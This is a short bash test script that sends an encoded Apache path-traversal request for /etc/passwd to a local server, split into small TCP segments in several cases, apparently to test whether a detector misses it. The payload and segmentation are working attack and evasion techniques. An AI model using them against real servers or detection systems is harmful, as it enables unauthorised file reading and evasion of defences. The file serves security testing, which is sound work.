#!/bin/bash
set -u
DIR=test_seg_all
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
REQ=$'GET '"$TARGET"$' HTTP/1.1\r\nHost: localhost:'"$PORT"$'\r\nConnection: close\r\n\r\n'

evasion "1. Fixed-size TCP segmentation (all-leak)"
seg_case a1_seg_1byte   "$REQ" 1  0.005 yes
seg_case a1_seg_3byte   "$REQ" 3  0.005 yes
seg_case a1_seg_6byte   "$REQ" 6  0.01  yes
seg_case a1_seg_12byte  "$REQ" 12 0.01  yes

evasion "2. Segmentation crossing URL token boundaries (all-leak)"
seg_case a2_seg_hex_boundary "$REQ" 5 0.005 yes
seg_case a2_seg_path_carve   "$REQ" 3 0.005 yes
seg_case a2_seg_crlf_carve   "$REQ" 2 0.005 yes

evasion "3. Segmented headers + full URL in last segment (all-leak)"
seg_case a3_headers_then_url "$REQ" 16 0.02 yes

finish